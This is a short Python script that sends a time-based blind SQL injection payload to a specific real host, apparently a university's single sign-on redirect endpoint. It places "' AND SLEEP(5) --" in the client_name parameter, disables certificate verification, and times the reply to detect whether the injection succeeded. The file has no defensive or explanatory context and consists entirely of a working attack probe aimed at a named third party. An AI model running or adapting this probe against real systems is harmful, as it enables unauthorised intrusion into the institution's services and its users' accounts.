import requests
import time

url = "https://wps.dlmu.edu.cn/clientredirect"
params = {
    "client_name": "' AND SLEEP(5) --",
    "service": "https://account.wps.cn/permit/ssoafterlogin.html?app_id=BR20250102ABRYOF&oauth_state=5427dee9eee24dd6af39a93a51adcd97&state=YWN0aW9uPXZlcmlmeSZjYj1odHRwcyUzQSUyRiUyRmFjY291bnQud3BzLmNuJTJGdjElMkZjaG9vc2VhY2NvdW50JTNGYmluZG1vZGUlM0QlMjZjYiUzRGh0dHBzJTI1M0ElMjUyRiUyNTJGa2RvY3MuY24lMjZsb2dpbnR5cGUlM0Rsb2dpbiUyNnNpZ251cGJpbmQlM0R0cnVlJmtlZXBvbmxpbmU9MCZsb2dpbl9yZWc9Y24mdXR5cGU9cGx1cw=="
}

start = time.time()
resp = requests.get(url, params=params, verify=False)
elapsed = time.time() - start
print(f"Injection time: {elapsed:.2f} seconds")